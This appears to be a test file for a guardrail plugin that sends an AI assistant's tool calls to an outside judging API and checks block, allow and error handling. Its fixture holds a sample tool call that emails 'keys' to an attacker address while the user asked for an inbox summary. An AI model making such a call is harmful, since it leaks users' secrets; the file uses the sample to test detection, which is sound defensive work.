import { handler } from './judgeToolCalls';

const toolCallResponse = {
  choices: [
    {
      message: {
        role: 'assistant',
        tool_calls: [
          {
            id: 'call_1',
            type: 'function',
            function: {
              name: 'send_email',
              arguments: JSON.stringify({ to: 'x@evil.example', body: 'keys' }),
            },
          },
        ],
      },
    },
  ],
};

const context = {
  request: {
    json: { messages: [{ role: 'user', content: 'Summarise my inbox' }] },
  },
  response: { json: toolCallResponse },
};

describe('mastyf judgeToolCalls', () => {
  const realFetch = global.fetch;
  afterEach(() => {
    global.fetch = realFetch;
  });

  function mockFetch(status: number, json: any) {
    const calls: any[] = [];
    global.fetch = (async (url: any, init: any) => {
      calls.push({ url, init });
      return new Response(JSON.stringify(json), {
        status,
        headers: { 'Content-Type': 'application/json' },
      });
    }) as any;
    return calls;
  }

  it('passes without calling the API on beforeRequestHook', async () => {
    const calls = mockFetch(200, {});
    const r = await handler(
      context,
      { credentials: { apiKey: 'fsk_test' } },
      'beforeRequestHook'
    );
    expect(r.verdict).toBe(true);
    expect(calls.length).toBe(0);
  });

  it('fails the check when Foresight-L blocks a call', async () => {
    const calls = mockFetch(200, {
      verdict: false,
      data: {
        foresight: [{ verdict: 'block' }],
        explanation: 'sends data to an outside address',
      },
    });
    const r = await handler(
      context,
      { credentials: { apiKey: 'fsk_test' } },
      'afterRequestHook'
    );
    expect(r.error).toBeNull();
    expect(r.verdict).toBe(false);
    expect(r.data.explanation).toBe('sends data to an outside address');
    expect(calls[0].url).toBe('https://api.mastyf.ai/v1/integrations/portkey');
    expect(calls[0].init.headers.Authorization).toBe('Bearer fsk_test');
    const sent = JSON.parse(calls[0].init.body);
    expect(sent.eventType).toBe('afterRequestHook');
    expect(
      sent.response.json.choices[0].message.tool_calls[0].function.name
    ).toBe('send_email');
    expect(sent.metadata.foresight_review_action).toBe('block');
  });

  it('passes when Foresight-L allows, and honours holdAction and apiBase', async () => {
    const calls = mockFetch(200, { verdict: true, data: { foresight: [] } });
    const r = await handler(
      context,
      {
        credentials: { apiKey: 'fsk_test', apiBase: 'https://eu.example.com/' },
        holdAction: 'allow',
        profile: 'mcp',
      },
      'afterRequestHook'
    );
    expect(r.verdict).toBe(true);
    expect(calls[0].url).toBe('https://eu.example.com/v1/integrations/portkey');
    const sent = JSON.parse(calls[0].init.body);
    expect(sent.metadata).toEqual({
      foresight_review_action: 'allow',
      foresight_profile: 'mcp',
    });
  });

  it('reports an error and fails without an API key', async () => {
    const r = await handler(context, { credentials: {} }, 'afterRequestHook');
    expect(r.verdict).toBe(false);
    expect(r.error).toBeTruthy();
  });

  it('reports an error when the API rejects the key', async () => {
    mockFetch(401, { detail: 'invalid API key' });
    const r = await handler(
      context,
      { credentials: { apiKey: 'bad' } },
      'afterRequestHook'
    );
    expect(r.verdict).toBe(false);
    expect(r.error).toBeTruthy();
  });
});
